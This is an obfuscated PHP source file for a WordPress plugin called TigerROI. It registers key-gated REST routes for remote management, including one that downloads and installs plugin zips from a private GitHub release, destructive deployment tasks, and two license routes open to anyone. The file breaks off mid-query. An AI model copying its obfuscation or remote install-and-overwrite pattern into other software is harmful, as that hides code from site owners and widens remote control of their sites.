<?php
if (!defined('ABSPATH')) {
    exit;
}
class TigerROI_API {
    protected $namespace = 'tigerroi/v1';
    public function __construct() {
        add_action('rest_api_init', [$this, 'register_routes']);
    }
    public function register_routes() {
        register_rest_route($this->namespace, '/user/current', ['methods'  => 'GET', 'callback'  => [$this, 'get_current_user_data'], 'permission_callback'  => [$this, 'check_user_is_logged_in']]);
        register_rest_route($this->namespace, '/license-pairing', ['methods'  => 'POST', 'callback'  => [$this, 'license_pairing'], 'permission_callback'  => '__return_true']);
        register_rest_route($this->namespace, '/license-deactivate', ['methods'  => 'POST', 'callback'  => [$this, 'license_deactivate'], 'permission_callback'  => '__return_true']);
        register_rest_route($this->namespace, '/autopost', ['methods'  => 'POST', 'callback'  => [$this, 'handle_autopost_submit'], 'permission_callback'  => [$this, 'check_manage_api_key']]);
        register_rest_route($this->namespace, '/autopost/keywords', ['methods'  => 'POST', 'callback'  => [$this, 'handle_autopost_keywords'], 'permission_callback'  => [$this, 'check_manage_api_key']]);
        register_rest_route($this->namespace, '/autopost/jobs', ['methods'  => 'GET', 'callback'  => [$this, 'handle_autopost_jobs_list'], 'permission_callback'  => [$this, 'check_manage_api_key']]);
        register_rest_route($this->namespace, '/autopost/job/(?P<job_id>[a-f0-9]{1,64})', ['methods'  => 'GET', 'callback'  => [$this, 'handle_autopost_job_status'], 'permission_callback'  => [$this, 'check_manage_api_key']]);
        register_rest_route($this->namespace, '/manage/enroll', ['methods'  => 'POST', 'callback'  => [$this, 'handle_manage_enroll'], 'permission_callback'  => [$this, 'check_manage_enroll_token']]);
        register_rest_route($this->namespace, '/manage/reset', ['methods'  => 'POST', 'callback'  => [$this, 'handle_manage_reset'], 'permission_callback'  => [$this, 'check_manage_api_key']]);
        register_rest_route($this->namespace, '/manage/ping', ['methods'  => 'GET', 'callback'  => [$this, 'handle_manage_ping'], 'permission_callback'  => [$this, 'check_manage_api_key']]);
        register_rest_route($this->namespace, '/manage/license', [['methods'  => 'GET', 'callback'  => [$this, 'handle_manage_license_get'], 'permission_callback'  => [$this, 'check_manage_api_key']], ['methods'  => 'POST', 'callback'  => [$this, 'handle_manage_license_post'], 'permission_callback'  => [$this, 'check_manage_api_key']]]);
        register_rest_route($this->namespace, '/manage/license/deactivate', [['methods'  => 'POST, DELETE', 'callback'  => [$this, 'handle_manage_license_deactivate'], 'permission_callback'  => [$this, 'check_manage_api_key']]]);
        register_rest_route($this->namespace, '/manage/license/validate', [['methods'  => 'POST', 'callback'  => [$this, 'handle_manage_license_validate'], 'permission_callback'  => [$this, 'check_manage_api_key']]]);
        register_rest_route($this->namespace, '/manage/update', ['methods'  => 'POST', 'callback'  => [$this, 'handle_manage_update'], 'permission_callback'  => [$this, 'check_manage_api_key']]);
        register_rest_route($this->namespace, '/manage/landing', [['methods'  => 'GET', 'callback'  => [$this, 'handle_manage_landing_get'], 'permission_callback'  => [$this, 'check_manage_api_key']], ['methods'  => 'POST', 'callback'  => [$this, 'handle_manage_landing_post'], 'permission_callback'  => [$this, 'check_manage_api_key']]]);
        register_rest_route($this->namespace, '/manage/landing/create', [['methods'  => 'POST', 'callback'  => [$this, 'handle_manage_landing_create'], 'permission_callback'  => [$this, 'check_manage_api_key']]]);
        register_rest_route($this->namespace, '/manage/landing/update', [['methods'  => 'POST, PUT, PATCH', 'callback'  => [$this, 'handle_manage_landing_update'], 'permission_callback'  => [$this, 'check_manage_api_key']]]);
        register_rest_route($this->namespace, '/manage/landing/delete', [['methods'  => 'POST, DELETE', 'callback'  => [$this, 'handle_manage_landing_delete'], 'permission_callback'  => [$this, 'check_manage_api_key']]]);
        register_rest_route($this->namespace, '/manage/landing/post-urls', [['methods'  => 'GET', 'callback'  => [$this, 'handle_manage_landing_post_urls'], 'permission_callback'  => [$this, 'check_manage_api_key']]]);
        register_rest_route($this->namespace, '/manage/ads-settings', [['methods'  => 'GET', 'callback'  => [$this, 'handle_manage_ads_get'], 'permission_callback'  => [$this, 'check_manage_api_key']], ['methods'  => 'POST', 'callback'  => [$this, 'handle_manage_ads_post'], 'permission_callback'  => [$this, 'check_manage_api_key']]]);
        register_rest_route($this->namespace, '/manage/header-footer', [['methods'  => 'GET', 'callback'  => [$this, 'handle_manage_headerfooter_get'], 'permission_callback'  => [$this, 'check_manage_api_key']], ['methods'  => 'POST', 'callback'  => [$this, 'handle_manage_headerfooter_post'], 'permission_callback'  => [$this, 'check_manage_api_key']]]);
        register_rest_route($this->namespace, '/manage/cmp', [['methods'  => 'GET', 'callback'  => [$this, 'handle_manage_cmp_get'], 'permission_callback'  => [$this, 'check_manage_api_key']], ['methods'  => 'POST', 'callback'  => [$this, 'handle_manage_cmp_post'], 'permission_callback'  => [$this, 'check_manage_api_key']]]);
        register_rest_route($this->namespace, '/manage/security', [['methods'  => 'GET', 'callback'  => [$this, 'handle_manage_security_get'], 'permission_callback'  => [$this, 'check_manage_api_key']], ['methods'  => 'POST', 'callback'  => [$this, 'handle_manage_security_post'], 'permission_callback'  => [$this, 'check_manage_api_key']]]);
        register_rest_route($this->namespace, '/manage/behaviour', [['methods'  => 'GET', 'callback'  => [$this, 'handle_manage_behaviour_get'], 'permission_callback'  => [$this, 'check_manage_api_key']], ['methods'  => 'POST', 'callback'  => [$this, 'handle_manage_behaviour_post'], 'permission_callback'  => [$this, 'check_manage_api_key']]]);
        register_rest_route($this->namespace, '/manage/pixel-gate', [['methods'  => 'GET', 'callback'  => [$this, 'handle_manage_pixel_gate_get'], 'permission_callback'  => [$this, 'check_manage_api_key']], ['methods'  => 'POST', 'callback'  => [$this, 'handle_manage_pixel_gate_post'], 'permission_callback'  => [$this, 'check_manage_api_key']]]);
        register_rest_route($this->namespace, '/manage/logs', ['methods'  => 'GET', 'callback'  => [$this, 'handle_manage_logs_get'], 'permission_callback'  => [$this, 'check_manage_api_key']]);
        register_rest_route($this->namespace, '/manage/legal-pages', [['methods'  => 'GET', 'callback'  => [$this, 'handle_manage_legal_pages_get'], 'permission_callback'  => [$this, 'check_manage_api_key']], ['methods'  => 'POST', 'callback'  => [$this, 'handle_manage_legal_pages_post'], 'permission_callback'  => [$this, 'check_manage_api_key']]]);
        register_rest_route($this->namespace, '/manage/deployment', [['methods'  => 'GET', 'callback'  => [$this, 'handle_manage_deployment_get'], 'permission_callback'  => [$this, 'check_manage_api_key']], ['methods'  => 'POST', 'callback'  => [$this, 'handle_manage_deployment_post'], 'permission_callback'  => [$this, 'check_manage_api_key']]]);
    }
    public function check_manage_enroll_token(WP_REST_Request $yxXx1) {
        if (TigerROI_Mgmt_Crypto::enroll_enabled()) {
            goto Q4T80;
        }
        return new WP_Error('enroll_disabled', 'Enrollment tidak tersedia pada build ini.', ['status'  => 403]);
        Q4T80: $NNq9X = is_ssl()  || isset($_SERVER['HTTP_X_FORWARDED_PROTO'])  && strtolower($_SERVER['HTTP_X_FORWARDED_PROTO'])  === 'https';
        if ($NNq9X) {
            goto aRRTf;
        }
        return new WP_Error('https_required', 'Enrollment wajib melalui HTTPS.', ['status'  => 400]);
        aRRTf: if (TigerROI_Mgmt_Crypto::verify_enroll_token($yxXx1->get_header('x-tigerroi-enroll'))) {
            goto qIcV4;
        }
        return new WP_Error('invalid_enroll_token', 'Enroll token tidak valid.', ['status'  => 401]);
        qIcV4: return true;
    }
    public function check_manage_api_key(WP_REST_Request $yxXx1) {
        if (TigerROI_Mgmt_Crypto::is_enrolled()) {
            goto zmWit;
        }
        return new WP_Error('not_enrolled', 'Situs belum ter-enroll.', ['status'  => 403]);
        zmWit: if (TigerROI_Mgmt_Crypto::verify_api_key($yxXx1->get_header('x-tigerroi-key'))) {
            goto PPKby;
        }
        return new WP_Error('invalid_key', 'API key tidak valid.', ['status'  => 401]);
        PPKby: return true;
    }
    public function handle_manage_enroll(WP_REST_Request $yxXx1) {
        if (!TigerROI_Mgmt_Crypto::is_enrolled()) {
            goto leAJI;
        }
        return new WP_REST_Response(['success'  => false, 'error'  => ['code'  => 'already_enrolled', 'message'  => 'Situs sudah ter-enroll. Lakukan /manage/reset terlebih dahulu.']], 409);
        leAJI: $EQ0yq = TigerROI_Mgmt_Crypto::site_id();
        $mv_GJ = TigerROI_Mgmt_Crypto::generate_api_key();
        TigerROI_Mgmt_Crypto::store_enrollment($EQ0yq, $mv_GJ);
        return new WP_REST_Response(['success'  => true, 'data'  => ['site_id'  => $EQ0yq, 'api_key'  => $mv_GJ, 'version'  => defined('TIGERROI_VERSION') ? TIGERROI_VERSION : '']], 200);
    }
    public function handle_manage_reset(WP_REST_Request $yxXx1) {
        TigerROI_Mgmt_Crypto::clear_enrollment();
        return new WP_REST_Response(['success'  => true, 'data'  => ['message'  => 'Enrollment direset. Situs dapat di-enroll ulang.']], 200);
    }
    public function handle_manage_ping(WP_REST_Request $yxXx1) {
        return new WP_REST_Response(['success'  => true, 'data'  => ['site_id'  => TigerROI_Mgmt_Crypto::site_id(), 'version'  => defined('TIGERROI_VERSION') ? TIGERROI_VERSION : '', 'php'  => PHP_VERSION, 'wp'  => get_bloginfo('version'), 'home_url'  => home_url(), 'time'  => time()]], 200);
    }
    private function license_state(): array {
        $E1JoK = get_option('tigerroi_settings', []);
        $Mab62 = (string) ($E1JoK['license_key'] ?? '');
        $oXIxX = isset($E1JoK['license_data'])  && is_array($E1JoK['license_data']) ? $E1JoK['license_data'] : [];
        $zvykI = (string) ($E1JoK['license_status'] ?? 'inactive');
        return ['domain'  => TigerROI_Helpers::get_current_domain(), 'license_set'  => $Mab62  !== '', 'license_key'  => self::mask_license_key($Mab62), 'license_status'  => $zvykI, 'active'  => $zvykI  === 'active', 'email'  => (string) ($oXIxX['email'] ?? ''), 'registration_date'  => (string) ($oXIxX['registration_date'] ?? ''), 'expiry_date'  => $oXIxX['expiry_date'] ?? null];
    }
    private static function mask_license_key(string $Mab62): string {
        $G4UKk = strlen($Mab62);
        if (!($G4UKk  === 0)) {
            goto Q9Gw7;
        }
        return '';
        Q9Gw7: if (!($G4UKk <= 8)) {
            goto GddK2;
        }
        return str_repeat('*', $G4UKk);
        GddK2: return substr($Mab62, 0, 4) . str_repeat('*', $G4UKk - 8) . substr($Mab62, -4);
    }
    private static function license_error_status(WP_Error $FdjRb): int {
        $EH2JQ = $FdjRb->get_error_code();
        if (!is_numeric($EH2JQ)) {
            goto lOPPC;
        }
        $zvykI = (int) $EH2JQ;
        if (!($zvykI >= 400  && $zvykI <= 599)) {
            goto qHDYA;
        }
        return $zvykI;
        qHDYA: lOPPC: return 502;
    }
    public function handle_manage_license_get(WP_REST_Request $yxXx1) {
        return $this->manage_ok($this->license_state());
    }
    public function handle_manage_license_post(WP_REST_Request $yxXx1) {
        $V0zJz = $yxXx1->get_json_params();
        $V0zJz = is_array($V0zJz) ? $V0zJz : $yxXx1->get_body_params();
        $k0wZC = trim((string) ($V0zJz['license_key'] ?? $yxXx1->get_param('license_key') ?? ''));
        if (!($k0wZC  === '')) {
            goto VYh20;
        }
        return $this->manage_err('missing_license_key', 'Field license_key wajib diisi.', 400);
        VYh20: $k0wZC = sanitize_text_field($k0wZC);
        $YTrgX = !empty($V0zJz['force'])  || !empty($yxXx1->get_param('force'));
        $xqM4t = get_option('tigerroi_settings', []);
        if (!(!$YTrgX  && ($xqM4t['license_status'] ?? '')  === 'active'  && hash_equals((string) ($xqM4t['license_key'] ?? ''), $k0wZC))) {
            goto BixqU;
        }
        return $this->manage_ok(['changed'  => false, 'message'  => 'Lisensi sudah aktif dengan key yang sama.'] + $this->license_state());
        BixqU: $W7ZA9 = TigerROI_License::perform_activation($k0wZC);
        if (!is_wp_error($W7ZA9)) {
            goto I55IS;
        }
        return $this->manage_err('activation_failed', $W7ZA9->get_error_message(), self::license_error_status($W7ZA9));
        I55IS: return $this->manage_ok(['changed'  => true, 'message'  => 'Lisensi berhasil diaktivasi.'] + $this->license_state());
    }
    public function handle_manage_license_deactivate(WP_REST_Request $yxXx1) {
        $W7ZA9 = TigerROI_License::perform_deactivation();
        if (!is_wp_error($W7ZA9)) {
            goto mP5Jp;
        }
        return $this->manage_err('deactivation_failed', $W7ZA9->get_error_message(), self::license_error_status($W7ZA9));
        mP5Jp: return $this->manage_ok(['message'  => 'Lisensi berhasil dinonaktifkan.'] + $this->license_state());
    }
    public function handle_manage_license_validate(WP_REST_Request $yxXx1) {
        $E1JoK = get_option('tigerroi_settings', []);
        if (!(trim((string) ($E1JoK['license_key'] ?? ''))  === '')) {
            goto mZ9wt;
        }
        return $this->manage_err('no_license_key', 'Belum ada license key tersimpan di situs ini.', 400);
        mZ9wt: $W7ZA9 = TigerROI_License::perform_validate_license();
        $HG220 = is_array($W7ZA9) ? !empty($W7ZA9['valid']) : false;
        return $this->manage_ok(['valid'  => $HG220, 'message'  => (string) ($W7ZA9['message'] ?? ($HG220 ? 'Lisensi valid.' : 'Lisensi tidak valid.'))] + $this->license_state());
    }
    public function handle_manage_update(WP_REST_Request $yxXx1) {
        if (TigerROI_Helpers::is_license_active()) {
            goto m0y4Y;
        }
        return $this->manage_err('license_inactive', 'Lisensi tidak aktif.', 403);
        m0y4Y: if (!get_transient('tigerroi_update_lock')) {
            goto S3_y1;
        }
        return $this->manage_err('update_in_progress', 'Update lain sedang berjalan.', 409);
        S3_y1: set_transient('tigerroi_update_lock', 1, 5 * MINUTE_IN_SECONDS);
        $ZrThW = function ($bzKCB) {
            delete_transient('tigerroi_update_lock');
            return $bzKCB;
        }
        ;
        if (class_exists('TigerROI_Updater')) {
            goto l5Gl9;
        }
        require_once TIGERROI_PLUGIN_DIR . 'includes/core/class-tigerroi-updater.php';
        l5Gl9: $pnHaT = TigerROI_Updater::resolve_pat();
        if (!empty($pnHaT)) {
            goto kNkjQ;
        }
        return $ZrThW($this->manage_err('no_token', 'Update token tidak tersedia pada build ini.', 500));
        kNkjQ: $tAtAF = $yxXx1->get_json_params() ?: [];
        $gm7mX = isset($tAtAF['version']) ? trim((string) $tAtAF['version']) : '';
        $e40S3 = TigerROI_Updater::github_repo();
        $vHqgq = 'https://api.github.com/repos/' . $e40S3 . '/releases';
        if ($gm7mX  === '') {
            goto NqTZC;
        }
        $hQ2MV = strpos($gm7mX, 'v')  === 0 ? $gm7mX : 'v' . $gm7mX;
        $GVoSY = $vHqgq . '/tags/' . rawurlencode($hQ2MV);
        goto OaHo_;
        NqTZC: $GVoSY = $vHqgq . '/latest';
        OaHo_: $FdjRb = '';
        $gojPS = $this->github_api_get($GVoSY, $pnHaT, $FdjRb);
        if (!($gojPS  === null)) {
            goto V9A8R;
        }
        return $ZrThW($this->manage_err('release_lookup_failed', $FdjRb ?: 'Gagal mengambil rilis.', 502));
        V9A8R: $o_gpc = isset($gojPS['tag_name']) ? (string) $gojPS['tag_name'] : '';
        $ZYptZ = isset($gojPS['assets'])  && is_array($gojPS['assets']) ? $gojPS['assets'] : [];
        $lIXQI = null;
        foreach ($ZYptZ as $hE3Yq) {
            if (!(!empty($hE3Yq['name'])  && preg_match('/\\.zip$/i', $hE3Yq['name']))) {
                goto HQYMc;
            }
            $lIXQI = $hE3Yq;
            goto KfC7I;
            HQYMc: IXSTx:
        }
        KfC7I: if (!(!$lIXQI  || empty($lIXQI['url']))) {
            goto mjb83;
        }
        return $ZrThW($this->manage_err('no_asset', 'Asset .zip tidak ditemukan pada rilis ' . $o_gpc . '.', 404));
        mjb83: $sr0vM = $this->download_release_asset($lIXQI['url'], $pnHaT, $FdjRb);
        if ($sr0vM) {
            goto LYO3x;
        }
        return $ZrThW($this->manage_err('download_failed', $FdjRb ?: 'Gagal mengunduh asset.', 502));
        LYO3x: $GARpZ = [];
        $W7ZA9 = $this->install_plugin_zip($sr0vM, $GARpZ);
        @unlink($sr0vM);
        if (!is_wp_error($W7ZA9)) {
            goto kAOkC;
        }
        error_log('[eslightads.id] /manage/update gagal: ' . $W7ZA9->get_error_message());
        return $ZrThW($this->manage_err('install_failed', $W7ZA9->get_error_message(), 500));
        kAOkC: if (!function_exists('get_plugin_data')) {
            require_once ABSPATH . 'wp-admin/includes/plugin.php';
        }
        $oXIxX = get_plugin_data(TIGERROI_PLUGIN_FILE, false, false);
        $BQYy5 = isset($oXIxX['Version']) ? $oXIxX['Version'] : '';
        error_log('[eslightads.id] /manage/update sukses → ' . $o_gpc . ' (v' . $BQYy5 . ')');
        return $ZrThW($this->manage_ok(['installed'  => true, 'requested'  => $gm7mX  !== '' ? $gm7mX : 'latest', 'release_tag'  => $o_gpc, 'version'  => $BQYy5, 'messages'  => $GARpZ]));
    }
    private function github_api_get($QTQZR, $pnHaT, &$FdjRb) {
        $WPtoE = wp_remote_get($QTQZR, ['timeout'  => 30, 'headers'  => ['Authorization'  => 'Bearer ' . $pnHaT, 'Accept'  => 'application/vnd.github+json', 'User-Agent'  => 'eslightads.id-Updater', 'X-GitHub-Api-Version'  => '2022-11-28']]);
        if (!is_wp_error($WPtoE)) {
            goto xPkzx;
        }
        $FdjRb = $WPtoE->get_error_message();
        return null;
        xPkzx: $EH2JQ = (int) wp_remote_retrieve_response_code($WPtoE);
        $V0zJz = json_decode(wp_remote_retrieve_body($WPtoE), true);
        if (!($EH2JQ  !== 200)) {
            goto cx6KX;
        }
        $jR1YL = is_array($V0zJz)  && isset($V0zJz['message']) ? $V0zJz['message'] : '';
        $FdjRb = 'GitHub API HTTP ' . $EH2JQ . ($jR1YL ? ': ' . $jR1YL : '');
        return null;
        cx6KX: return is_array($V0zJz) ? $V0zJz : null;
    }
    private function download_release_asset($Kd2Xp, $pnHaT, &$FdjRb) {
        require_once ABSPATH . 'wp-admin/includes/file.php';
        $WPtoE = wp_remote_get($Kd2Xp, ['timeout'  => 300, 'redirection'  => 0, 'headers'  => ['Authorization'  => 'Bearer ' . $pnHaT, 'Accept'  => 'application/octet-stream', 'User-Agent'  => 'eslightads.id-Updater']]);
        if (!is_wp_error($WPtoE)) {
            goto AFkzL;
        }
        $FdjRb = $WPtoE->get_error_message();
        return false;
        AFkzL: $EH2JQ = (int) wp_remote_retrieve_response_code($WPtoE);
        $IZgiJ = wp_remote_retrieve_header($WPtoE, 'location');
        if (!(($EH2JQ  === 301  || $EH2JQ  === 302  || $EH2JQ  === 307)  && $IZgiJ)) {
            goto GaUmJ;
        }
        $sDZ6h = download_url($IZgiJ, 300);
        if (!is_wp_error($sDZ6h)) {
            goto x17K3;
        }
        $FdjRb = $sDZ6h->get_error_message();
        return false;
        x17K3: return $sDZ6h;
        GaUmJ: if (!($EH2JQ  === 200)) {
            goto hk4eG;
        }
        $V0zJz = wp_remote_retrieve_body($WPtoE);
        if (!($V0zJz  === '')) {
            goto p9C8g;
        }
        $FdjRb = 'Body asset kosong.';
        return false;
        p9C8g: $sDZ6h = wp_tempnam('tigerroi-update.zip');
        if ($sDZ6h) {
            goto hyt9U;
        }
        $FdjRb = 'Gagal membuat file sementara.';
        return false;
        hyt9U: file_put_contents($sDZ6h, $V0zJz);
        return $sDZ6h;
        hk4eG: $FdjRb = 'Gagal mengunduh asset (HTTP ' . $EH2JQ . ').';
        return false;
    }
    private function install_plugin_zip($sr0vM, &$GARpZ) {
        require_once ABSPATH . 'wp-admin/includes/file.php';
        require_once ABSPATH . 'wp-admin/includes/misc.php';
        require_once ABSPATH . 'wp-admin/includes/plugin.php';
        require_once ABSPATH . 'wp-admin/includes/class-wp-upgrader.php';
        if (class_exists('WP_Ajax_Upgrader_Skin')) {
            goto eRM6T;
        }
        require_once ABSPATH . 'wp-admin/includes/class-wp-ajax-upgrader-skin.php';
        eRM6T: if (!(get_filesystem_method()  !== 'direct')) {
            goto Wrzfw;
        }
        return new WP_Error('fs_not_direct', 'Filesystem tidak mendukung penulisan langsung (butuh metode direct).');
        Wrzfw: if (WP_Filesystem()) {
            goto VZqkO;
        }
        return new WP_Error('fs_init_failed', 'Gagal menginisialisasi WP_Filesystem.');
        VZqkO: $GhqJC = is_plugin_active(TIGERROI_PLUGIN_BASENAME);
        $HhqAK = new WP_Ajax_Upgrader_Skin();
        $K20ly = new Plugin_Upgrader($HhqAK);
        $W7ZA9 = $K20ly->install($sr0vM, ['overwrite_package'  => true]);
        $GARpZ = $HhqAK->get_upgrade_messages();
        if (!is_wp_error($W7ZA9)) {
            goto dsg2u;
        }
        return $W7ZA9;
        dsg2u: if (!is_wp_error($HhqAK->result)) {
            goto aZTDT;
        }
        return $HhqAK->result;
        aZTDT: if (!$HhqAK->get_errors()->has_errors()) {
            goto rnuqT;
        }
        return $HhqAK->get_errors();
        rnuqT: if (!($W7ZA9  !== true)) {
            goto s_qeG;
        }
        return new WP_Error('install_failed', 'Instalasi tidak menghasilkan status sukses.');
        s_qeG: if (!($GhqJC  && !is_plugin_active(TIGERROI_PLUGIN_BASENAME))) {
            goto nF3VJ;
        }
        activate_plugin(TIGERROI_PLUGIN_BASENAME);
        nF3VJ: return true;
    }
    public function handle_manage_legal_pages_get(WP_REST_Request $yxXx1) {
        require_once TIGERROI_PLUGIN_DIR . 'api/page-generator/includes/legal-pages.php';
        $RHmJ1 = tigerroi_pagegen_status();
        $Br8wd = [];
        foreach ($RHmJ1 as $vuwMS) {
            if (!empty($vuwMS['exists'])) {
                goto s8zzf;
            }
            $Br8wd[] = $vuwMS['title'];
            s8zzf: l9woU:
        }
        shAda: return $this->manage_ok(['pages'  => $RHmJ1, 'missing'  => $Br8wd, 'complete'  => empty($Br8wd), 'supported'  => tigerroi_pagegen_default_titles()]);
    }
    public function handle_manage_legal_pages_post(WP_REST_Request $yxXx1) {
        require_once TIGERROI_PLUGIN_DIR . 'api/page-generator/includes/legal-pages.php';
        $oXIxX = $yxXx1->get_json_params() ?: [];
        $GG2Li = trim(sanitize_text_field($oXIxX['ai_key'] ?? ''));
        if (!($GG2Li  === '')) {
            goto Ocfea;
        }
        return $this->manage_err('missing_ai_key', 'ai_key wajib diisi.', 400);
        Ocfea: if (!(strlen($GG2Li) < 16)) {
            goto y7Xtl;
        }
        return $this->manage_err('invalid_ai_key', 'ai_key tidak valid — terlalu pendek.', 400);
        y7Xtl: $ME_EM = tigerroi_pagegen_normalize_titles($oXIxX['pages'] ?? null);
        if (!(!empty($oXIxX['pages'])  && empty($ME_EM))) {
            goto qxigj;
        }
        return $this->manage_err('invalid_pages', 'Tidak ada judul yang dikenali. Judul yang didukung: ' . implode(', ', tigerroi_pagegen_default_titles()) . '.', 400);
        qxigj: @set_time_limit(300);
        $hpG9N = tigerroi_pagegen_generate($GG2Li, $ME_EM);
        $p6OOb = tigerroi_pagegen_tally($hpG9N);
        if (!($p6OOb['failed'] > 0  && $p6OOb['created']  === 0  && $p6OOb['skipped']  === 0)) {
            goto P35Z8;
        }
        return $this->manage_err('generate_failed', $hpG9N[0]['message'] ?? 'Gagal membuat halaman legal.', 502);
        P35Z8: return $this->manage_ok(['created'  => $p6OOb['created'], 'skipped'  => $p6OOb['skipped'], 'failed'  => $p6OOb['failed'], 'pages'  => $hpG9N]);
    }
    public function handle_manage_deployment_get(WP_REST_Request $yxXx1) {
        require_once TIGERROI_PLUGIN_DIR . 'api/deployment/includes/deployment-tools.php';
        return $this->manage_ok(tigerroi_deploy_status());
    }
    public function handle_manage_deployment_post(WP_REST_Request $yxXx1) {
        require_once TIGERROI_PLUGIN_DIR . 'api/deployment/includes/deployment-tools.php';
        $tAtAF = $yxXx1->get_json_params() ?: [];
        if (!(!array_key_exists('tasks', $tAtAF)  || $tAtAF['tasks']  === null  || $tAtAF['tasks']  === ''  || $tAtAF['tasks']  === [])) {
            goto p3QQp;
        }
        return $this->manage_err('missing_tasks', 'tasks wajib diisi — endpoint ini destruktif dan tidak punya default. Kirim "all" atau daftar dari: ' . implode(', ', tigerroi_deploy_supported_tasks()) . '.', 400);
        p3QQp: $SJekh = tigerroi_deploy_normalize_tasks($tAtAF['tasks']);
        if (!empty($SJekh)) {
            goto Zn4LK;
        }
        return $this->manage_err('invalid_tasks', 'Tidak ada task yang dikenali. Task yang didukung: ' . implode(', ', tigerroi_deploy_supported_tasks()) . '.', 400);
        Zn4LK: if (!get_transient('tigerroi_deploy_lock')) {
            goto IJTkd;
        }
        return $this->manage_err('deploy_in_progress', 'Deployment lain sedang berjalan.', 409);
        IJTkd: set_transient('tigerroi_deploy_lock', 1, 10 * MINUTE_IN_SECONDS);
        try {
            $hpG9N = tigerroi_deploy_run_tasks($SJekh);
        }
        finally {
            delete_transient('tigerroi_deploy_lock');
        }
        $p6OOb = tigerroi_deploy_tally($hpG9N);
        error_log('[eslightads.id] /manage/deployment: ' . implode(',', $SJekh) . ' → ' . $p6OOb['ok'] . ' ok, ' . $p6OOb['failed'] . ' gagal');
        if (!($p6OOb['failed'] > 0  && $p6OOb['ok']  === 0)) {
            goto ZxcnR;
        }
        return $this->manage_err('deployment_failed', $hpG9N[0]['details'] ?? 'Seluruh task deployment gagal.', 502);
        ZxcnR: return $this->manage_ok(['ran'  => $p6OOb['ran'], 'ok'  => $p6OOb['ok'], 'failed'  => $p6OOb['failed'], 'tasks'  => $SJekh, 'results'  => $hpG9N, 'status'  => tigerroi_deploy_status()]);
    }
    private function manage_ok($oXIxX) {
        return new WP_REST_Response(['success'  => true, 'data'  => $oXIxX], 200);
    }
    private function manage_err($EH2JQ, $Xc2b_, $zvykI = 400) {
        return new WP_REST_Response(['success'  => false, 'error'  => ['code'  => $EH2JQ, 'message'  => $Xc2b_]], $zvykI);
    }
    public function handle_manage_logs_get(WP_REST_Request $yxXx1) {
        global $wpdb;
        $kzApL = $wpdb->prefix . TIGERROI_DB_PREFIX . 'logs';
        if (!($wpdb->get_var($wpdb->prepare('SHOW TABLES LIKE %s', $kzApL))  !== $kzApL)) {
            goto OjsLa;
        }
        return $this->manage_err('no_table', 'Tabel logs belum ada di situs ini.', 404);
        OjsLa: $OZVf9 = (bool) TigerROI_Helpers::get_option('simpan_log', true);
        $hqEaB = !empty($wpdb->get_results("\123\x48\x4f\127\40\103\117\x4c\x55\x4d\116\x53\x20\106\122\x4f\x4d\x20\x60{$kzApL
    }
    \x60\x20\114\111\x4b\x45\40\47\164\141\155\x70\x69\154\137\x6c\160\47"));
    $ICmBF = $hqEaB ? 'tampil_lp' : '0';
    $DWiUQ = $yxXx1->get_param('mode')  === 'rows' ? 'rows' : 'summary';
    $mANgk = $this->logs_datetime($yxXx1->get_param('since'));
    $F0FB1 = $this->logs_datetime($yxXx1->get_param('until'));
    if (!($mANgk  === null)) {
        goto GlvDb;
    }
    return $this->manage_err('bad_since', 'Parameter `since` wajib, format Y-m-d atau Y-m-d H:i:s.', 400);
    GlvDb: if (!($F0FB1  === null)) {
        goto N5M0w;
    }
    $F0FB1 = TigerROI_Helpers::current_date_time();
    N5M0w: $MrZhi = ['date_time >= %s', 'date_time <= %s'];
    $fWUhO = [$mANgk, $F0FB1];
    $OF2xf = (string) $yxXx1->get_param('slug');
    if (!($OF2xf  !== '')) {
        goto yhkRV;
    }
    $MrZhi[] = 'slug = %s';
    $fWUhO[] = $OF2xf;
    yhkRV: $w3bcV = implode(' AND ', $MrZhi);
    if (!($DWiUQ  === 'summary')) {
        goto QjqEh;
    }
    $Nv5xa = $wpdb->prepare("\123\105\114\x45\x43\x54\40\104\x41\124\105\137\106\117\x52\x4d\x41\124\x28\144\x61\164\145\137\x74\x69\x6d\x65\x2c\40\47\45\45\x59\55\x25\x25\155\55\x25\x25\x64\x20\x25\x25\110\x3a\x30\60\x3a\x30\x30\x27\51\40\101\123\x20\150\157\165\x72\54\xa\40\x20\x20\40\40\40\40\x20\40\x20\40\x20\40\40\40\x20\40\40\x20\x20\x20\40\40\x20\x73\x6c\x75\147\x2c\12\x20\x20\40\40\40\x20\40\x20\x20\40\40\40\x20\x20\40\40\x20\x20\40\x20\40\x20\x20\40\x73\x74\141\x74\165\163\54\12\x20\x20\40\x20\x20\x20\x20\x20\x20\x20\40\x20\40\40\x20\x20\x20\x20\x20\40\x20\40\40\x20\x53\x55\x4d\x28\103\101\123\x45\x20\x57\x48\x45\116\x20\162\145\x71\165\x65\163\x74\x5f\165\162\x69\x20\114\x49\113\105\40\x27\45\45\x61\165\x74\x6f\137\x72\145\x66\x72\x65\x73\150\75\x31\x25\45\47\x20\124\110\105\116\x20\x31\40\x45\x4c\x53\x45\40\x30\x20\x45\116\104\51\x20\x41\x53\40\x72\x65\146\x72\145\x73\150\x5f\x68\157\x70\163\x2c\12\40\40\x20\40\x20\x20\x20\x20\40\x20\x20\x20\x20\40\40\x20\x20\x20\x20\x20\40\x20\x20\40\x53\x55\x4d\50\103\x41\123\x45\40\127\x48\x45\x4e\40\x72\x65\161\x75\x65\163\164\137\x75\162\x69\40\x4c\111\x4b\105\40\x27\45\x25\x61\x75\164\x6f\137\162\145\146\x72\x65\163\150\75\61\45\x25\47\40\x54\110\x45\x4e\x20\60\x20\x45\x4c\x53\x45\40\61\40\x45\116\104\51\x20\101\x53\40\x61\162\162\151\166\x61\x6c\x73\x2c\12\40\40\40\x20\x20\x20\40\40\x20\x20\40\x20\40\x20\x20\40\x20\x20\x20\40\40\x20\x20\x20\123\x55\115\x28{$ICmBF
}
\x29\40\x41\123\x20\x73\x68\157\167\x6e\137\x6c\160\54\xa\x20\40\x20\x20\40\40\x20\x20\x20\x20\x20\40\40\40\40\40\40\40\x20\40\x20\40\40\x20\103\117\125\x4e\124\50\52\x29\40\101\123\x20\x74\x6f\164\x61\154\xa\x20\40\x20\x20\x20\x20\40\40\40\40\40\x20\40\x20\40\40\40\40\x20\x46\122\x4f\115\x20{$kzApL
}
\12\40\x20\40\x20\x20\x20\x20\x20\40\40\40\40\40\40\x20\x20\40\x20\x57\x48\105\122\x45\40{$w3bcV
}
